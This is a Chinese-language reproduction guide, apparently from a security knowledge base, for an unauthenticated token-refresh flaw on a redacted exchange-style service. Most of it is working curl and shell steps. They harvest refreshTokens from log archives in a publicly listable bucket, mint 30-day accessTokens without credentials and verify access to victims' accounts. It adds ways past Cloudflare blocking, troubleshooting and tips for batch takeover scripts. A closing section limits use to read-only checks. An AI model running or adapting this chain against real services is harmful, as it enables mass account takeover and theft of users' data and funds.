# UAA 刷新端点无客户端鉴权：一枚 refreshToken 换 30 天 accessToken

## 0. 一句话

`POST /v1/uaa/authorize/token/refresh` 把 **query 里的 refreshToken 当作唯一凭据**，不要求 `Authorization`、不校验设备指纹、不做任何客户端绑定。任何拿到一枚有效 refreshToken 的人（不需要账号密码、不需要登录态、不需要原 accessToken 有效）都能为受害账户签发新的 **30 天** accessToken，并立即以该身份调用业务接口。

与「公开对象存储日志包泄露 token」组合后，攻击面从"token 过期即失效"变成**可持续续签的账户接管**。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 凭据 | 一枚未过期的 `refreshToken`（JWT）。来源可以是日志包/前端缓存/客户端抓包/任何泄露面 |
| 鉴权 | **不需要** Authorization、Cookie、登录态、验证码、device 指纹 |
| 网络面 | 直连 API 源站域名（本例 `app.<domain>`），必须带浏览器 User-Agent，否则 Cloudflare 456 |
| 参数位置 | `refreshToken` 必须在 **query string**，放 JSON body 会 400 |
| 原 accessToken | **无需有效**，这正是该缺陷的核心价值 |

## 2. 复现

### 2.1 取 refreshToken（示例：日志包泄露面）
```bash
H=https://static2.<domain>
curl -sk --noproxy '*' "$H/?list-type=2&prefix=app/user/rpt/&max-keys=1000" \
  | grep -o '<Key>[^<]*' | sed 's/<Key>//'
curl -sk --noproxy '*' -o p.zip "$H/app/user/rpt/<YYYYMMDD_HHMMSS_hash>.zip"
unzip -o -q p.zip -d p/
grep -aoE '"refreshToken":"[^"]+"' p/*.log | sort -u
# 也顺手取 uid 做去重：grep -aoE '"userId":[0-9]+' p/*.log | sort -u
```
refreshToken 的 JWT payload 形如：
```
{"accountId":<uid>,"userId":<uid>,"sub":"<email>","exp":<unix>}
```
`exp` 通常远长于 accessToken，这也是"续签一次可长期在线"的原因。

### 2.2 无任何身份凭据换新 accessToken
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
RT='<refreshToken>'

curl -sk -A "$UA" -X POST \
  "https://app.<domain>/v1/uaa/authorize/token/refresh?refreshToken=$RT" \
  -H 'Content-Type: application/json' -d '{}'
```
预期：
```json
{"code":0,"msg":"Success.","data":{"accessToken":"eyJhbGciOiJSUzI1NiJ9..."}}
```
> 注意 `-d '{}'`：body 传什么都不影响结果，服务端根本不看。这也说明它不是"某个 body 字段缺失导致的放行"。

### 2.3 立刻用新 token 验证（必须做）
```bash
NEW_AT='<上一步的 data.accessToken>'
curl -sk -A "$UA" -H "Authorization: Bearer $NEW_AT" \
  "https://app.<domain>/v1/user/getUserInfo"
```
预期：`{"code":0,"data":{"accountId":<uid>,"email":"<脱敏>","mobile":"<脱敏>",...}}`

边界对照（无 token）：
```bash
curl -sk -A "$UA" "https://app.<domain>/v1/user/getUserInfo"
# {"code":401,"msg":"Token expire."}  ← 说明该接口本需鉴权
```

### 2.4 阴性对照（决定这条漏洞是否成立）
| 变体 | 请求 | 预期响应 | 说明 |
|---|---|---|---|
| 正常 | query 带真实 refreshToken | `code:0` + accessToken | 签发成功 |
| 随机值 | query 带 40 位 `a` | `code:1` "The system is busy, please try again later." | 校验存在 |
| 缺参 | query 不带 | `code:400` "Request error." | 缺参被拦 |
| 位置错 | 放 JSON body | `code:400` "Request error." | 只认 query |
| 无鉴权头 | 全部请求都不带 Authorization | 同上 | 证明无客户端鉴权 |

四种失败形态同时出现，才能排除"任何请求都返回 code:0 的通配放行"。

### 2.5 确认有效期
```bash
python3 - <<'PY'
import base64,json,sys
t=sys.argv[1] if len(sys.argv)>1 else ''
PY
# 手工：取 JWT 第二段，base64url 解码
echo '<JWT 第二段>' | base64 -d 2>/dev/null
# 比对 exp - iat ≈ 2592000s（30 天）
```

## 3. 判据汇总

| 观察点 | 成立 | 不成立 |
|---|---|---|
| 刷新接口 | 200 + `code:0` + `data.accessToken` 为三段 JWT | `code:1/401/400`、或返回 HTML |
| 无鉴权 | 请求里没有任何 Authorization/Cookie 仍成功 | 去掉 Authorization 后失败（说明有客户端鉴权） |
| 新 token 可用 | `/v1/user/getUserInfo` → `code:0` + 真实字段 | `code:401 Token expire.` |
| 有效期 | 解 JWT 后 `exp-iat` 约 30 天 | 只有几分钟（可能只是短期会话 token） |
| 阴性对照 | 随机/缺参/错位置三种都被拒 | 任意值都成功 → 是通配放行，另类问题 |

## 4. 与「公开桶泄露 accessToken」的关系（重要增量）

已有条目 `公开-S3-桶内客户端日志导出包泄露-accessToken-交易所用户账户批量接管`（KB #597）证明了：桶匿名可列 → 日志明文含 **accessToken 与 refreshToken** → accessToken 可直接接管账户，但结论停在"accessToken 过期即失效"。

本条是它的**下一步**：日志里的 refreshToken 同样可用，且刷新端点不绑客户端。影响差异：
- 原链：只能用到 JWT exp 为止（约 30 天），且只能取近 30 天的包。
- 本条：只要 refreshToken 未过期，**随时可续**；即使第一次发现的 accessToken 已过期，也能"复活"该账户会话。批量脚本里应对每个 uid 保存 refreshToken 而不是只用 accessToken。

## 5. 失败时的常见原因

- **HTTP 456 / 403**：缺浏览器 UA，或用了 `www.` 前置域名（部分路径被 444）。换 `app.` 源站 + Chrome UA。
- **`code:1` "The system is busy, please try again later."**：refreshToken 无效/已被轮换/已过期。换更新的日志包样本；同一包里可能有多个用户，别只试第一条。
- **`code:400` "Request error."**：refreshToken 放进了 body、或没做 URL 编码（JWT 里有 `+` `/` `=`，务必用 `--data-urlencode` 或脚本 encode）。
  正确写法：`curl -G -X POST --data-urlencode "refreshToken=$RT" ...`
- **`code:401`**：该账号被封禁，或路径写错（确认是 `/v1/uaa/authorize/token/refresh`，不是 v2 或去掉 uaa）。
- **只看 HTTP 200 就下结论**：这套网关业务失败也返回 200，必须判 `code`。
- **忘记验证新 token**：拿到 accessToken 不算完，必须打到 `/v1/user/getUserInfo` 之类需鉴权接口，看到 `code:0` + 真实字段才算签发有效。

## 6. 纪律

只做签发 + 只读验证（getUserInfo / 余额类只读接口）。不复用续签出的 token 做改密、改邮箱、提现、下单、划转等写操作。报告与入库中 uid / 邮箱 / 手机号一律脱敏为 `<REDACTED>`，只保留"字段可读出"的证据形态。
